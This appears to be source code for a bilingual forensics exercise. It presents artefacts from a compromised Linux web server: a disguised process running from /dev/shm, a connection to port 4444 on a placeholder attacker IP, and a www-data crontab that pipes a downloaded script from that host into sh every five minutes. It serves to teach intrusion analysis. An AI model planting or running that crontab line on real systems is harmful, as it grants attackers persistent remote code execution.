import { DatasetLab, type Artefact } from '../../components/DatasetLab';

const ARTEFACTS: Artefact[] = [
  { name: "processus.txt", title: {"fr":"Processus (extrait)","en":"Processes (excerpt)"}, text: "pid   ppid  uid  nom          executable\n812   1     0    sshd         /usr/sbin/sshd\n1033  1     33   nginx        /usr/sbin/nginx\n2210  1033  33   sh           /usr/bin/dash\n2214  2210  33   kworker/u8   /dev/shm/.k (deleted)\n2301  2     0    kworker/0:1  [noyau]" },
  { name: "reseau.txt", title: {"fr":"Connexions","en":"Connections"}, text: "pid   proto  local              distant             etat\n1033  tcp    0.0.0.0:443        -                   LISTEN\n2214  tcp    192.0.2.15:51822   203.0.113.66:4444   ESTABLISHED" },
  { name: "persistance.txt", title: {"fr":"Crontab de www-data","en":"Crontab of www-data"}, text: "*/5 * * * * curl -s http://203.0.113.66/u | sh" },
];

export default function Lab() {
  return <DatasetLab artefacts={ARTEFACTS} />;
}
